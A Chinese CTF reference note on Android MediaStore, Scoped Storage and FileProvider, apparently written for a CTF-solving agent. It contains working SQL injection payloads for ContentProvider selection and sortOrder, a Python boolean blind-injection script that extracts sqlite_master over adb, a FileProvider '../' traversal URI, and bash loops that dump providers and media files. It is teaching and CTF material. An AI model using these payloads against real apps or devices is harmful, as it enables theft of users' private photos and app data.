---
title: "CTF Mobile - Android 媒体库、Scoped Storage 与文件共享"
categories: ["mobile"]
topics:
  - "MediaStore 数据模型与关键列"
  - "ContentResolver 查询注入面"
  - "Scoped Storage 版本演进与权限模型"
  - "FileProvider 共享 URI 与越权读取"
  - "媒体选择器与 Android 13/14 权限细分"
  - "缩略图与缓存残留取证"
signals:
  - "ContentResolver.query 的 selection 或 sortOrder 由字符串拼接、未见 selectionArgs"
  - "AndroidManifest 声明 READ_MEDIA_IMAGES / READ_MEDIA_VIDEO / MANAGE_EXTERNAL_STORAGE"
  - "targetSdk 29 且 requestLegacyExternalStorage=\"true\""
  - "应用声明 FileProvider（androidx.core.content.FileProvider 或 ${applicationId}.fileprovider）"
  - "日志或 Intent extra 出现 content://media/external/images/media"
  - "MediaStore 查询结果含 _data / relative_path / volume_name 列"
  - "报错含 'no such column' 或 'Invalid column' 且列名来自用户输入"
  - "adb shell content query --uri content://media/external/images/media 能返回行"
load_when: "目标涉及相册/文件管理/分享功能、出现 content:// 或 MediaStore 查询、需要判断分区存储对读写路径的影响时加载本文"
---

# CTF Mobile - Android 媒体库、Scoped Storage 与文件共享

> **适用版本**：Android 7.0–15（API 24–35）；分区存储自 Android 10（API 29）引入、Android 11（API 30）强制、Android 13（API 33）细分媒体权限、Android 14（API 34）默认部分照片访问
> **最后更新**：2026-12-13
> **覆盖**：MediaStore 列模型与查询面、selection/projection/sortOrder 注入、分区存储四代行为、FileProvider 配置与越权、选择器与残留取证
> **参考**：Android Developers 存储训练文档、MediaStore 参考、FileProvider 参考、OWASP MASTG、SQLite 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

媒体库这条线的关键不是「有 content provider」（那是通用 provider 主题，本文只在 FileProvider 处一带而过），而是「谁在拼 SQL」。MediaStore 本身是系统 provider，注入进得去只能看到 media 库；真正危险的是应用自己写的 `ContentProvider.query` 把 `selection` 拼进 `SQLiteDatabase.query`，或者 `openFile` 把 `Uri` 的 path 段直接接到私有目录上。

判据（看到 X 说明 Y）：

- 反编译代码里出现 `" WHERE " + xxx`、`"_id=" + id` 或 `query(uri, projection, selection, null, sortOrder)` 且 `selectionArgs` 传 `null`，说明存在可注入的原始 SQL 片段。
- `sortOrder` 参数来自 Intent extra / WebView 参数 / 网络响应，说明注入点是「最后一段自由文本」，SQLite 允许在 ORDER BY 后接子查询与分号。
- manifest 里 `android:requestLegacyExternalStorage="true"` 且 targetSdk 为 29，说明应用仍在旧存储模型，`_data` 绝对路径可写、`WRITE_EXTERNAL_STORAGE` 仍生效。
- manifest 里 targetSdk ≥ 30 但没有 `MANAGE_EXTERNAL_STORAGE`，说明只能通过 MediaStore/SAF 访问共享媒体，路径穿越类利用的成功率下降。
- 出现 `READ_MEDIA_VISUAL_USER_SELECTED`（API 34）或 `PickVisualMedia`，说明应用接入了照片选择器，「部分访问」态下只拿得到用户选中的 URI。
- 应用声明了 `androidx.core.content.FileProvider` 且 `android:exported="false"` + `grantUriPermissions="true"`，说明共享面在「临时授权 URI」而非直接导出，重点转向 URI 转发与授权范围。
- `<paths>` 里出现 `<root-path name="root" path="." />`，说明 FileProvider 把整个文件系统根映射进来了，`getUriForFile` 的白名单形同虚设。
- `adb shell content query --uri content://<authority>/<path>` 直接返回行，说明 provider 未加读权限且 exported，可脱离应用直接枚举。
- `MediaStore` 查询返回列里有 `_data`（API 29 起弃用但仍存在），说明老代码仍在用绝对路径，可作为路径穿越的跳板。
- 应用崩溃栈里出现 `SQLiteException: unrecognized token` 且 token 来自请求参数，说明注入已生效但语法需微调（引号/注释符）。

决策（看到 X → 下一步）：

| 观察 | 下一步 |
| --- | --- |
| selection 由字符串拼接、args 为 null | 构造 `1=1) UNION SELECT ... --` 试列数，先定投影列数 |
| sortOrder 可控但 selection 不可控 | 在 ORDER BY 后接 `(CASE WHEN (SELECT ...) THEN 1 ELSE 2 END)` 做盲注 |
| 有 `<root-path>` 的 FileProvider | 找 `getUriForFile` 调用点，构造 `../` 段尝试越出白名单 |
| `_data` 可写且 targetSdk=29 | 直接向共享目录写 payload，再用 `content://` 读回 |
| provider 无权限且 exported | `content query` 全量拖库，再 `content call` 探自定义方法 |
| 只申请了部分照片权限（API 34） | 用选择器返回的 URI 反查 `_data`，确认能否扩展到其他媒体 |
| 应用把缩略图缓存在 `cache/` | 从 `/data/data/<pkg>/cache` 找未清理的原始图 |

按序补测清单（命中即止）：

1. `aapt2 dump badging base.apk | grep -E 'sdkVersion|permission'` —— 先定 targetSdk 与权限集合，决定存储模型。
2. `aapt2 dump xmltree base.apk --file res/xml/file_paths.xml` —— 直接读 FileProvider 的映射表，看有没有 `root-path` / `external-path` 通配。
3. `adb shell dumpsys package <pkg> | grep -i provider -A5` —— 列 provider 的 authority、exported、grantUriPermissions。
4. `adb shell content query --uri content://<authority>/<path> --projection "*"` —— 一条命令验证是否可直读。
5. `jadx` 里搜 `query(`、`rawQuery(`、`openFile(`、`getUriForFile(` —— 定位拼接点与路径拼装点。
6. `adb shell ls -l /sdcard/Android/data/<pkg>/files/` —— 确认外部私有目录是否可写、是否被分区存储隔离。

## 核心知识点

### MediaStore 数据模型与关键列

- MediaStore 是系统 `MediaProvider` 暴露的虚拟表集合，按 volume 分库：`external`（`VOLUME_EXTERNAL`）、`external_primary`（`VOLUME_EXTERNAL_PRIMARY`）、`internal`，以及 Android 10+ 的 `content://media/<volume>/...` 形态。
- 主要集合：`Images.Media`、`Video.Media`、`Audio.Media`、`Downloads`、`Files`，URI 形如 `content://media/external/images/media`。
- 关键列：`_id`（主键）、`_data`（绝对路径，API 29 弃用但仍可读）、`display_name`、`mime_type`、`size`、`date_added`、`date_modified`、`title`、`width`/`height`、`orientation`。
- Android 10+ 新增：`relative_path`（如 `DCIM/Camera/`）、`volume_name`、`is_pending`（0/1，写入中的占位）、`owner_package_name`、`is_trashed`、`generation_modified`。
- `relative_path` 是分区存储下的路径表达，与 `_data` 存在映射关系；写入时设置 `RELATIVE_PATH` + `DISPLAY_NAME`，系统负责拼出真实路径。
- `MediaStore.Images.Media.insertImage` 等便捷方法内部走 `ContentResolver.insert`，会触发 `IS_PENDING` 流程，抢在 `is_pending=1` 时读取可拿到不完整文件。
- `getContentUri(volumeName)` 与 `EXTERNAL_CONTENT_URI` 的区别在于多卷设备（SD 卡）上的寻址；`VOLUME_EXTERNAL` 是跨卷的合并视图，只读。
- `MediaStore.setRequireOriginal(uri)` 可请求原始文件的 `FileDescriptor`，触发 `ACCESS_MEDIA_LOCATION` 权限（API 29+），是读取 EXIF 定位的门槛。
- 查询可带 `QUERY_ARG_LIMIT`/`QUERY_ARG_OFFSET`（API 30+ 的 Bundle 重载），老式五参 `query` 没有 limit 入口，分页靠 `sortOrder` 里拼 `LIMIT`。
- `MediaScannerConnection.scanFile` 触发重扫；手写文件到共享目录后不扫，MediaStore 里查不到，是「明明写成功却读不到」的常见原因。

### 查询注入：projection / selection / sortOrder 三处

- `ContentResolver.query(uri, projection, selection, selectionArgs, sortOrder)` 五个参数里，`projection` 与 `sortOrder` 完全不做转义，`selection` 只有 `selectionArgs` 走绑定参数。
- `projection` 注入的现实价值最低：列名不合法直接抛 `SQLiteException: no such column`，但可用来做列名枚举（报错即不存在）。
- `selection` 注入的经典载荷：`_id=1) UNION SELECT 1,2,3 --`，需要先确定 provider 内部 SQL 的括号结构与列数。
- `sortOrder` 注入不需要闭合括号，直接 `name ASC, (SELECT ...) DESC` 即可，SQLite 允许 ORDER BY 里带标量子查询，是盲注首选。
- SQLite 无 `SLEEP()`，时间盲注要靠 `randomblob(N * 1000000)` 制造延迟；布尔盲注靠 `CASE WHEN ... THEN 1 ELSE 2 END`。
- 栈内查询用 `sqlite_master` 拿表结构：`UNION SELECT name,sql FROM sqlite_master`，前提是列数与类型能对上。
- 报错注入可直接抛数据：SQLite 的 `load_extension` 通常被禁，但 `CAST` 类型错误、`json` 函数报错、`printf` 截断都能带出片段。
- 系统 MediaProvider 内部对 `selection` 做了列白名单校验（非法列直接拒绝），注入大概率只在「应用自写 provider 包了 MediaStore」时成立。
- 若 provider 用 `rawQuery` 且把整个 `uri.getQueryParameter("where")` 拼进去，就是完整 SQL 注入，可 `UNION` 到同库任意表。
- 判据口诀：报错里有用户输入的片段 → 注入成立；只有固定错误文案 → 是参数校验而非注入。

```python
# 布尔盲注骨架：按列位置逐字符取 sqlite_master
import subprocess
def q(cond):
    # cond 是注入进 sortOrder 的布尔表达式
    out = subprocess.run(["adb","shell","content","query","--uri",
        "content://com.target.app.items","--sort", "name ASC, CASE WHEN (%s) THEN 1 ELSE 2 END" % cond,
        "--projection","_id"], capture_output=True, text=True).stdout
    return out.strip().splitlines()[1].startswith("Row: 0")  # 真值时首行仍是 0 号
blob = ""
for i in range(1, 200):
    for c in range(32, 127):
        if q("substr((SELECT sql FROM sqlite_master LIMIT 1),%d,1)='%s'" % (i, chr(c))):
            blob += chr(c); break
    else:
        break
print(blob)
```

### Scoped Storage 的版本分水岭

- Android 9 及以下：`WRITE_EXTERNAL_STORAGE` 是全局开关，任何应用可读写 `/sdcard` 任意路径，`_data` 即真实路径。
- Android 10（API 29）：引入分区存储，应用默认只能看到自己的 `Android/data/<pkg>/` 与 MediaStore；可用 `android:requestLegacyExternalStorage="true"` opt-out 回到旧模型。
- Android 11（API 30）：targetSdk ≥ 30 强制分区存储，`requestLegacyExternalStorage` 被忽略；新增 `MANAGE_EXTERNAL_STORAGE`（需用户到设置页授权，`ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION`）。
- Android 11 同时恢复「写自己的 `Android/data` 目录」与「通过 MediaStore 写共享媒体」两条合法路径，`_data` 仍可读但不可直接写。
- Android 12（API 31）：`MANAGE_EXTERNAL_STORAGE` 上架受限，`_data` 访问进一步收紧，路径穿越写共享目录基本失效。
- Android 13（API 33）：读权限拆成 `READ_MEDIA_IMAGES`、`READ_MEDIA_VIDEO`、`READ_MEDIA_AUDIO`，`WRITE_EXTERNAL_STORAGE` 变成 no-op；未申请对应媒体类型的应用查 MediaStore 只看到自己创建的文件。
- Android 14（API 34）：默认给「部分照片访问」，新增 `READ_MEDIA_VISUAL_USER_SELECTED`；未申请时系统弹选择器，应用只拿选中项，`_data` 反查范围随之下缩。
- 权限与可见性矩阵（按 targetSdk 与已授权集合判断能查到什么）：

| 场景 | 判据 | 可见范围 |
| --- | --- | --- |
| targetSdk 29 + legacy=true | manifest 有 `requestLegacyExternalStorage` | 全盘可读写，`_data` 直用 |
| targetSdk ≥ 30 + 无媒体权限 | `dumpsys package` 无 `READ_MEDIA_*` | 仅本应用创建的文件 |
| targetSdk 33 + `READ_MEDIA_IMAGES` | 已授权 IMAGES | 全部图片，视频不可见 |
| targetSdk 34 + `VISUAL_USER_SELECTED` | 只有部分授权 | 用户选中的图片/视频 |
| 任意版本 + `MANAGE_EXTERNAL_STORAGE` | AppOps 已允许 | 近似全盘，含 `Android/data` |

- `Environment.getExternalStorageDirectory()` 在分区存储下仍返回 `/sdcard`，但写入被重定向到应用沙箱，属「路径对、落点错」的经典坑。
- `MediaStore.Downloads` 是分区存储下唯一可写的公共目录（需 `RELATIVE_PATH=Download/`），也常被用来投放 payload。

### FileProvider 的 paths 配置与越权

- 声明四要素：`android:authorities="${applicationId}.fileprovider"`、`android:exported="false"`、`android:grantUriPermissions="true"`、`<meta-data android:name="android.support.FILE_PROVIDER_PATHS" android:resource="@xml/file_paths"/>`。
- `<paths>` 子元素与对应根目录：`<files-path>`→`getFilesDir()`、`<cache-path>`→`getCacheDir()`、`<external-path>`→`Environment.getExternalStorageDirectory()`、`<external-files-path>`→`getExternalFilesDir()`、`<external-cache-path>`、`<root-path>`→`/`。
- `<root-path name="r" path="."/>` 意味着 authority 可映射到整个文件系统，`getUriForFile(ctx, authority, "/data/data/other/db")` 会返回合法 URI，只要调用方能拿到该 API。
- FileProvider 内部用 `File.getCanonicalPath()` 规范化后做前缀校验，`../` 不会被直接穿透，但符号链接（symlink）仍可能绕过，取决于版本实现。
- URI 形态：`content://<authority>/<name>/<relative-path>`，`<name>` 来自 paths 的 `name` 属性，返回时用 `Uri.encode` 处理路径段。
- 共享靠 `FLAG_GRANT_READ_URI_PERMISSION`（临时授权给接收方 Intent）；授权只对单个 URI 生效，`ClipData` 里可带多个 URI 一起授权。
- `Intent.setClipData` + `addFlags(FLAG_GRANT_READ_URI_PERMISSION)` 是标准分享写法；若同时设置 `FLAG_GRANT_PERSISTABLE_URI_PERMISSION` 且未 `takePersistableUriPermission`，授权会随进程结束消失。
- 越权读取的判据：接收方在没有 `READ_EXTERNAL_STORAGE` 的情况下 `openInputStream(uri)` 成功，说明授权链成立。
- `FileProvider.getUriForFile` 对未映射路径抛 `IllegalArgumentException: Failed to find configured root`，这条报错可用来探测白名单边界。
- `android:exported="true"` 的 FileProvider（少见但存在）允许任意应用按 authority 直接构造 URI 读取，无需任何授权。
- `androidx.core.content.FileProvider` 与自写 ContentProvider 的差异：前者内置 `query` 只支持 `_display_name`/`_size` 列，不暴露 `_data`。

```xml
<!-- res/xml/file_paths.xml：危险与安全配置的对照 -->
<paths>
  <root-path name="root" path="." />          <!-- 危险：映射整个 / -->
  <external-path name="ext" path="." />       <!-- 危险：映射整个外部存储 -->
  <files-path name="files" path="." />        <!-- 安全：仅应用私有 files -->
  <cache-path name="cache" path="thumbs/" />  <!-- 安全：仅 cache 子目录 -->
</paths>
```

### content:// 越权面与 URI 授权链

- `content://` 越权的三个条件：provider exported（或调用方持有匹配权限）、authority 可知、目标 URI 可构造；缺一不可。
- `android:grantUriPermissions="true"` 只影响「能否通过 Intent 临时授权」，与 provider 是否 exported 无关。
- `FLAG_GRANT_READ_URI_PERMISSION` 的授权对象是「接收 Intent 的组件所在 uid」，转发给第三方后授权不继承，除非再次显式 `grantUriPermission`。
- 常见链：A 应用导出一个 Activity 接收 `content://` 并直接 `openInputStream` 后回显 → 攻击者传入 `content://media/external/images/media/1` 读图，或传入其他 provider 的 URI 做 SSRF。
- `ContentResolver.openFileDescriptor` 与 `openInputStream` 走同一授权检查；`ParcelFileDescriptor.fromFd` 可以绕过部分基于路径的检查（需要在同进程内）。
- `ContentProvider.openFile` 若把 `uri.getPath()` 拼进 `new File(baseDir, path)`，`../` 可穿越到上层目录；这是应用自写 provider 的典型漏洞，系统 MediaProvider 已在 `openFile` 里做规范化。
- `content call`（`adb shell content call --uri content://... --method <m>`）可调用 provider 的 `call()` 扩展方法，很多应用把「调试/管理」能力塞在这里。
- `content query --projection "*"` 能直接列全表；`--where` 传的是 selection 原文，可用于验证注入。
- 权限绕过的一种常见写法：`android:readPermission` 未声明但 `android:exported="true"`，等价于任何应用可读。

### 选择器、缩略图与残留取证

- Android 13+ 的 Photo Picker（`PickVisualMedia`、`ACTION_PICK_IMAGES`）返回只读 URI，应用无需任何存储权限；URI 授权随进程存活，长期持有需 `takePersistableUriPermission`。
- 选择器返回的 URI 形如 `content://media/picker/<id>/media/<id>`，与 `EXTERNAL_CONTENT_URI` 不同，用它直接查 `_data` 常失败，需先 `getContentResolver().openFileDescriptor` 再 `getFD` 读。
- 缩略图残留三处：`/data/data/<pkg>/cache/`（应用自建）、`/sdcard/DCIM/.thumbnails/`（Android 9 及以下的系统缩略图缓存）、MediaStore 的 `is_pending=0` 但 `_data` 指向已被删除文件的悬空行。
- 取证价值在于：原图被删后缩略图仍在，尺寸虽小但常含 EXIF 片段；系统 `.thumbnails` 目录在 Android 10+ 已不再维护。
- `MediaStore` 的删除是「标记 + 延迟清理」，`is_trashed=1` 的行在 `date_expires` 之前仍可通过 `QUERY_ARG_MATCH_TRASHED` 查到。
- `_data` 列在 API 29 后官方不保证准确，但实测仍是真实路径；用它做「URI → 文件」映射比 `relative_path` 拼串可靠。
- 应用自建缩略图目录往往不随相册删除而清理，`find /data/data/<pkg> -name '*.jpg' -newer` 可按时间筛出最近访问的原图副本。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 数据模型层（MediaStore 的列与 URI 语义、SQLite 的注入语义）｜L2 实现/库层（MediaProvider 的列白名单、FileProvider 的前缀校验、androidx 组件行为）｜L3 环境层（Scoped Storage 四代、媒体权限细分、picker 授权、`content` 命令）｜L4 题型层（provider 注入题，还是分区存储下的路径/授权题）。
- **L1｜MediaStore 列模型**：仍然成立。`_id`、`_data`、`display_name`、`mime_type`、`size`、`date_added` 这些列在 API 35 上仍在，`_data` 自 API 29 弃用但可读；Android 10 起新增的 `relative_path`、`volume_name`、`is_pending`、`is_trashed` 才是分区存储下的主表达，判据是「能不能从 URI 拿到真实路径」而不是「列还在不在」。
- **L1｜查询注入的三个入口**：仍然成立。`projection` 与 `sortOrder` 完全不做转义，`selection` 只有 `selectionArgs` 走绑定参数；SQLite 没有 `SLEEP()`，时间盲注靠 `randomblob` 制造延迟，布尔盲注靠 `CASE WHEN`，这些语义不随 Android 版本变化。
- **L2｜系统 MediaProvider 的列白名单**：窗口收窄。系统 provider 内部对 `selection`/`projection` 做列校验，非法列直接拒绝，注入基本只在「应用自写 provider 包了一层 MediaStore」时成立；2023 年后系统侧校验更严，命中 `no such column` 就该转去 `projection` 枚举列名而不是硬试 `UNION`。
- **L2｜FileProvider 的 paths 配置**：仍然成立。`<root-path path=".">` 把整个文件系统映射进 authority，`<external-path path=".">` 映射整个外部存储，两者都是危险配置；内部用 `getCanonicalPath()` 规范化后做前缀校验，`../` 不直接穿透，但 symlink 能否绕过取决于 androidx 版本，实测比推理可靠。
- **L3｜Scoped Storage 的分水岭**：仍然成立。Android 10（API 29）引入、Android 11（API 30）对 targetSdk ≥ 30 强制、`requestLegacyExternalStorage` 从此被忽略；Android 13（API 33）把读权限拆成 `READ_MEDIA_IMAGES`/`VIDEO`/`AUDIO` 并让 `WRITE_EXTERNAL_STORAGE` 变 no-op，判据要先看 targetSdk 再谈路径。
- **L3｜Android 14 的部分照片访问**：窗口收窄。API 34（2023-10）新增 `READ_MEDIA_VISUAL_USER_SELECTED`，未申请时系统弹选择器，应用只拿选中项；picker 返回的 URI 形如 `content://media/picker/...`，用 `_data` 反查常失败，必须先 `openFileDescriptor` 再读，这条改变了「拿到 URI 就能拼路径」的老套路。
- **L3｜`content` 命令与 shell 权限**：条件可用。`content query --uri ... --projection "*"` 仍是验证 provider 可读的最快手段，但 Android 11 起 `--where` 的原文注入受 shell 域 SELinux 与 provider 权限双重限制，同一载荷在真机与模拟器上结果可能不同，判据要区分「权限拒绝」与「语法拒绝」。
- **L3｜缩略图与残留取证**：条件可用。系统 `.thumbnails` 目录在 Android 10 后不再维护，残留主要落在应用自己的 `cache/`；`is_trashed=1` 的行在清理前仍可查，`_data` 悬空行说明文件已删但记录还在，这三类残留的判据都是 mtime 与行数对比，而不是「还能不能打开」。
- **L4｜题型重心**：条件可用。2023 年后「导出 provider + SQL 注入」题减少（系统 provider 更难注入），主流转向 FileProvider 的 URI 转发/授权链、分区存储下的「路径对但落点错」以及 picker 授权范围；先跑 `aapt2 dump xmltree --file res/xml/file_paths.xml` 能一步定方向。
- **验证**：`adb shell content query --uri <uri> --projection "_id"` 至少返回一行 `Row:`，且 `aapt2 dump xmltree app.apk --file res/xml/file_paths.xml` 能看到映射表；注入类题目再补一条布尔表达式，真/假两种取值下行序不同才算盲注通道成立。

## 攻击链与解题流程

### Step 1 定位存储模型与权限面

**目的**：先确定应用处在哪一代存储模型，决定后续用「直接路径」还是「URI + 授权」。

**命令**：

```bash
aapt2 dump badging base.apk | grep -E 'sdkVersion|uses-permission'
aapt2 dump xmltree base.apk --file res/xml/file_paths.xml
adb shell dumpsys package com.target.app | grep -E 'READ_MEDIA|MANAGE_EXTERNAL|requestLegacy'
```

**失败分支**：`file_paths.xml` 不在 res/xml 下（被改名或内联）时，用 `unzip -l base.apk | grep -i xml` 列出全部 xml，再逐个 `aapt2 dump xmltree --file`；manifest 混淆导致 grep 不到权限时改看 `jadx` 里的 `checkSelfPermission` 调用。

### Step 2 枚举 provider 与可直读面

**目的**：把「哪些 content:// 我能碰」列成清单，区分 exported provider 与需要授权的 FileProvider。

**命令**：

```bash
adb shell dumpsys package com.target.app | sed -n '/Providers:/,/^$/p'
adb shell content query --uri content://com.target.app.items --projection "*"
adb shell content query --uri content://media/external/images/media --projection "_id,_data,display_name" 2>&1 | head
```

**失败分支**：`content query` 报 `Permission Denial` → 记录需要哪个权限，转 Step 3 的授权链；报 `Unknown URI` → authority 拼错，用 `dumpsys` 的 `authorities=` 值复核；无输出但退出码 0 → provider 存在但表为空，换 `content call` 探方法。

### Step 3 构造注入或 URI 越权

**目的**：在可控参数上验证注入是否成立，或验证 URI 授权是否可扩展到非预期文件。

**命令**：

```bash
# 注入面：sortOrder 可控时先测布尔盲注是否成立
adb shell content query --uri content://com.target.app.items \
  --sort "name ASC, CASE WHEN (SELECT count(*) FROM sqlite_master)>0 THEN 1 ELSE 2 END"
# 越权面：用 FileProvider authority 拼一个私有目录 URI
adb shell am start -n com.attacker/.Leak -d "content://com.target.app.fileprovider/files/../databases/app.db"
```

**失败分支**：注入报 `no such column` → 说明是列名校验而非拼接，改从 `projection` 枚举合法列；URI 报 `Failed to find configured root` → 映射表里没有该前缀，读 `file_paths.xml` 重挑路径；`SecurityException` → 授权链断在接收方，改走 `grantUriPermission` 或 `ClipData` 多 URI 授权。

### Step 4 落地数据并处理分区存储干扰

**目的**：把命中的数据/文件真正取到主机侧，处理 `_data` 失效、pending、WAL 等落盘差异。

**命令**：

```bash
adb exec-out content read --uri content://com.target.app.items/1 > item.bin
adb shell "content query --uri content://media/external/images/media --projection _data" | sed 's/.*_data=//' | tr -d '\r' > paths.txt
while read p; do adb exec-out cat "$p" > "img_$(basename "$p")" 2>/dev/null; done < paths.txt
```

**失败分支**：`content read` 不存在（老版本 toolbox）→ 改用 `adb shell cat` 拼 URI 或用应用自身导出功能；`_data` 指向不存在文件 → 换 `relative_path` + `DISPLAY_NAME` 重新拼路径；读取被 `is_pending=1` 拒绝 → 等待或轮询 `is_pending` 变化。

### Step 5 取证解析与边界确认

**目的**：在解出的库/图中找到 flag，并确认结论不是「权限不足导致的空结果」假阴性。

**命令**：

```bash
sqlite3 media.db ".tables" "select _id,_data,size from files order by date_modified desc limit 10;"
exiftool -a -u -g1 img_*.jpg | grep -iE 'gps|comment|make|model'
binwalk -e item.bin 2>/dev/null || strings -n 6 item.bin | grep -iE 'flag|token'
```

**失败分支**：`sqlite3` 报库损坏 → 可能是 MediaStore 的 WAL 未合并，补 `-wal`/`-shm` 重开；图片无 EXIF → 检查是否被重编码（尺寸变小、量化表异常），回到缩略图目录找原始缓存；全空 → 复核 Step 2 的授权状态，确认 `READ_MEDIA_*` 是否真的授予。

## 常见变体与绕过

- **legacy 存储回退**：targetSdk 29 + `requestLegacyExternalStorage="true"` 时 `_data` 可直接写；判据是 `adb shell ls -l /sdcard/Android/data/<pkg>` 能看到应用自建文件，且 `WRITE_EXTERNAL_STORAGE` 授予后写入成功。
- **MANAGE_EXTERNAL_STORAGE 兜底**：用户手动授权后近似全盘；判据是 `adb shell appops get <pkg> MANAGE_EXTERNAL_STORAGE` 返回 `allow`。
- **root-path 通配的 FileProvider**：`<root-path path=".">` 让任意路径可映射；判据是 `getUriForFile` 对 `/data/data/<other>/x` 不抛异常。
- **导出的 FileProvider**：`exported="true"` 时无需授权；判据是另一应用直接用 authority 构造 URI 即可 `openInputStream`。
- **URI 转发链**：A 导出组件把收到的 `content://` 直接往下传；判据是攻击者传入的 URI 在返回结果里原样出现（回显型 SSRF）。
- **ClipData 多 URI 授权**：一次分享授权多个 URI，接收方可逐个读取；判据是 `getClipData().getItemCount()` 大于 1。
- **缩略图存活**：原图删除后缩略图仍在 `cache/`；判据是 `find cache -name '*.jpg'` 的 mtime 晚于相册删除时间。
- **is_trashed 残留**：删除进回收站未清空；判据是查询加 `QUERY_ARG_MATCH_TRASHED` 后行数增加。
- **`_data` 悬空行**：MediaStore 记录存在但文件已删；判据是 `_data` 路径 `ls` 报 `No such file`，此时改读缩略图或备份。
- **Downloads 投放**：分区存储下唯一可写公共目录；判据是 `RELATIVE_PATH=Download/` 写入成功且 `content://media/external/downloads` 可查。
- **跨卷绕过**：SD 卡 volume 的权限检查弱于 primary；判据是 `content://media/<uuid>/images/media` 可查而 primary 被拒。

## 工具与脚本模板

- `aapt2 dump badging <apk>`：读 targetSdk、权限、`requestLegacyExternalStorage` 是否出现在 badging 输出。
- `aapt2 dump xmltree <apk> --file res/xml/file_paths.xml`：直接读 FileProvider 映射，判断有无 `root-path`。
- `apkanalyzer manifest print <apk>`：grep provider 的 authority、exported、grantUriPermissions。
- `jadx-gui <apk>`：搜 `query(`、`rawQuery(`、`openFile(`、`getUriForFile(` 定位拼接点。
- `adb shell content query --uri <uri> --projection "*" --where "<sel>" --sort "<order>"`：五参之外的命令行入口，注入验证主力。
- `adb shell content call --uri <uri> --method <name> --arg <k>:<v>`：调用 provider 的 `call()` 扩展方法。
- `adb shell appops get <pkg> MANAGE_EXTERNAL_STORAGE`：确认全盘访问是否被授予。
- `adb shell dumpsys media.provider`：看 MediaProvider 的卷状态与挂载点，判断 `external_primary` 是否可用。
- `sqlite3 <db>`：`".tables"`、`"PRAGMA journal_mode"`、`"select * from sqlite_master"` 三连。
- `exiftool -a -u -g1 <img>`：读 EXIF 全字段，含 GPS、缩略图内嵌段。
- `frida -U -f <pkg> -l hook_query.js --no-pause`：hook `ContentResolver.query`，把 `selection`/`selectionArgs` 打出来定位注入点。
- `mitmproxy`：抓应用调后端下发 `sortOrder` 的场景，改响应验证参数是否直达 SQL。
- `content://` 直读脚本：见下方 bash，一条命令拉全表并打印列名。

```bash
# 枚举设备上所有可用 provider 并尝试直读（CTF 里"哪个能读"的通用解法）
for u in $(adb shell dumpsys package | grep -oE 'content://[a-zA-Z0-9._/-]+' | sort -u); do
  out=$(adb shell content query --uri "$u" --projection "*" 2>&1)
  case "$out" in
    *"Permission Denial"*|*"Unknown URI"*|*"Error"*) ;;
    *"Row:"*) echo "=== $u"; echo "$out" | head -5 ;;
  esac
done
```

依赖：`adb`、`aapt2`、`sqlite3`；`exiftool`/`frida`/`mitmproxy` 为可选增强。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `content query` 返回空但退出码 0 | provider 存在但当前 uid 无可见行（分区存储过滤） | 补 `READ_MEDIA_*` 授权，或用应用自身进程（Frida）查询 |
| 注入 `UNION SELECT` 报列数不匹配 | provider 内部 SQL 的投影列数与猜测不符 | 先用 `projection` 逐列试，从报错里数出列数 |
| `_data` 读到的文件 `No such file` | MediaStore 悬空行 / 文件已删 | 改读缩略图缓存，或查 `is_trashed` |
| 写 `/sdcard/xxx` 成功但 MediaStore 查不到 | 未触发媒体扫描 | `MediaScannerConnection.scanFile` 或写 `Downloads` 集合 |
| `getUriForFile` 抛 `Failed to find configured root` | 路径不在 paths 白名单内 | 读 `file_paths.xml` 找最宽前缀，或改传 `root-path` 覆盖的路径 |
| 部分照片权限下只看到少数图 | API 34 的 `VISUAL_USER_SELECTED` | 用选择器 URI 反查 `_data`，确认可扩展范围 |
| `content call` 报 `Method not found` | `call()` 未实现或方法名不符 | 从 `jadx` 里读 `call()` 的 `switch` 分支取真实方法名 |
| FileProvider URI 被 `SecurityException` 拒 | 接收方未持有授权 | 发 Intent 时加 `FLAG_GRANT_READ_URI_PERMISSION` + `ClipData` |
| SQLite 注入有回显但数据乱码 | 内容为 BLOB 或 UTF-16 | 用 `hex()` 包裹再取，或 `CAST(x AS TEXT)` |

验证：`adb shell content query --uri <uri> --projection "_id"` 返回至少一行 `Row: N`，才算 provider 可读，空输出要区分「无权限」与「无数据」。
验证：注入用的布尔表达式在真/假两种取值下返回行序不同，才算盲注通道成立，仅「不报错」不算。
验证：`getUriForFile` 对目标路径未抛 `IllegalArgumentException`，才算映射覆盖到该目录。
验证：`adb shell appops get <pkg> MANAGE_EXTERNAL_STORAGE` 为 `allow` 时，`/sdcard` 任意路径写入成功才算全盘可用。
验证：缩略图文件 mtime 晚于原图删除时间，才能断定是「残留」而非「未删」。

## 进阶方向

- MediaProvider 内部 SQL 的列白名单实现：在 AOSP `MediaProvider` 源码里定位 `SQLiteQueryBuilder.setProjectionMap`，验证哪些列名可注入穿透。
- `is_pending` 竞态：在两个进程里并发 insert / read，测量 `is_pending=1` 窗口内可读到的字节范围，验证「读半截文件」是否可稳定复现。
- FileProvider 的规范化实现差异：对比 androidx 不同版本对 symlink 与 `..` 的处理，构造 symlink 指向 `/data/data/<pkg>/databases` 测试是否越界。
- Android 14 部分访问的真实边界：在只授权 `VISUAL_USER_SELECTED` 的设备上，用选择器 URI 反查同目录其他文件，测 `_data` 是否泄露全路径。
- `MANAGE_EXTERNAL_STORAGE` 的 AppOps 判定路径：验证 `appops set` 直接改状态能否绕过设置页授权，以及重启后是否保持。
- `MediaStore.Downloads` 作为投放点的持久性：写入后被杀软/系统清理的概率，验证「写一次长期可用」是否成立。
- 跨卷（SD 卡）权限差异：在 `content://media/<uuid>/...` 上重跑 primary 的注入载荷，比对返回差异，确认是否真的更宽松。

## 参考来源

- Android Developers — Access media files from shared storage：https://developer.android.com/training/data-storage/shared/media （访问于 2026-12-13）
- Android Developers — Storage updates in Android 11（分区存储强制与 MANAGE_EXTERNAL_STORAGE）：https://developer.android.com/about/versions/11/privacy/storage （访问于 2026-12-13）
- Android Developers — MediaStore 参考（列定义与 URI 构造）：https://developer.android.com/reference/android/provider/MediaStore （访问于 2026-12-13）
